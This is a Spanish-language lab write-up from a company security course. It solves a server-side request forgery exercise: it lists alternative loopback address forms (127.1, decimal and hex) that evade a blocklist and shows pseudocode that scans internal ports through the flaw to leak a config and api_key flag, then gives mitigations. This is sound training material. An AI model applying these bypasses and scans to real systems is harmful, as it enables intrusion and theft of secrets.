![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-VI%20CSRF%20%2F%20SSRF-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-7%20Lab%20Cotizaciones%20D%C3%B3lar-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-SSRF%20visible%20%2B%20port%20scan-critical)

# 💵 Objetivo 7 — Laboratorio "Cotizaciones Dólar" (SSRF visible + port scan interno)

> ℹ️ **Nota:** Entrega del **Módulo VI** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

> App que muestra cotizaciones del dólar desde varias **fuentes** (URLs). Hay un servicio interno en `/config/security` **"solo accesible desde localhost"**, y la app interna **escucha en un puerto del rango 4000-6000** (no se sabe cuál). Objetivo: llegar a ese servicio.

---

## 🔍 Análisis

La página levanta las cotizaciones llamando a **`POST /check-stock`** con un body JSON `{ "url": "..." }`: **el servidor** hace la petición a esa URL y **devuelve el contenido** en el campo `data`.

```http
POST /check-stock
Content-Type: application/json

{ "url": "https://example.com" }
```
```json
{ "data": "<!doctype html>...Example Domain..." }   ← SSRF VISIBLE (reenvía el contenido)
```

➡️ Es una **SSRF visible**: puedo hacer que el servidor fetchee cualquier URL y **ver la respuesta**.

### El filtro (y su bypass)

Apuntando a `localhost` / `127.0.0.1` el server los rechaza:

| Host | Respuesta |
|---|---|
| `localhost` | `400` *"El dominio localhost no está permitido"* |
| `127.0.0.1`, `0.0.0.0` | `400` *"No se permiten direcciones IP directas"* |
| **`127.1`** | ✔ llega al loopback |
| **`0`** (= 0.0.0.0) | ✔ llega |
| **`2130706433`** (decimal) | ✔ llega |
| **`0x7f000001`** (hex) | ✔ llega |

El filtro es una **lista negra de strings** (`localhost` y el formato IP con puntos) → se evade con representaciones alternativas de la misma IP (ver [Obj 5](05-que-es-ssrf.md)). Usé **`127.1`**.

---

## 💥 Explotación: port scan por SSRF

El servicio interno está en **un** puerto de `[4000, 6000]`. Con la SSRF visible escaneé el rango apuntando a `http://127.1:<port>/config/security` y distinguiendo:
- **`200` + contenido real** → ¡el puerto! 
- `200` + `404 Not Found` → hay un server pero no está esa ruta.
- `503`/error → puerto cerrado (connection refused).

```js
// 2001 peticiones (en lotes paralelos) a /check-stock
for (port = 4000..6000)
  POST /check-stock { "url": "http://127.1:" + port + "/config/security" }
// Resultado: puerto 5001 -> 200 con contenido (los demás: 1 en 404, el resto cerrados)
```

El **puerto 5001** devolvió el config:

```json
{
  "allowed_origins": ["http://localhost:5000"],
  "api_key": "bff48bf153224fbfdb8f6cc898cd7bb1",
  "enable_2fa": false,
  "encryption_method": "AES-256",
  "jwt_algorithm": "HS256",
  "password_min_length": 8,
  "session_timeout": 3600
}
```

El **`api_key`** es el flag.

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **SSRF visible** en `POST /check-stock` (`{url}`) |
| Bypass del filtro | `localhost`/IP-con-puntos bloqueados → usar `127.1` (o decimal/hex) |
| Técnica | **port scan interno** por SSRF sobre `[4000,6000]` → puerto **5001** |
| **Flag** (`api_key`) | `bff48bf153224fbfdb8f6cc898cd7bb1` |

Juez: **válido** → laboratorio **Resuelto** (~13% lo resolvió). ✅

---

## 🛡️ Mitigación

- **No fetchear URLs arbitrarias del usuario.** Si hay que hacerlo, **allowlist de hosts** (no lista negra de strings).
- **Resolver la URL y validar la IP real** (rechazar loopback/privadas/link-local/metadata, IPv4 e IPv6, incl. formatos decimal/hex/abreviados) — ver [Obj 6](06-defensa-cliente-http-seguro.md).
- **No seguir redirecciones**, timeout y tope de tamaño; conectar a la IP ya validada (`ConnectCallback`) contra DNS rebinding.
- **Segmentación de red / firewall de salida:** el front no debería poder alcanzar el puerto del servicio interno; `/config/security` no debería ser alcanzable "solo por estar en localhost" (eso lo vuelve blanco de SSRF).
- No distinguir con mensajes/tiempos "cerrado" vs "404" (habilita el port-scan).
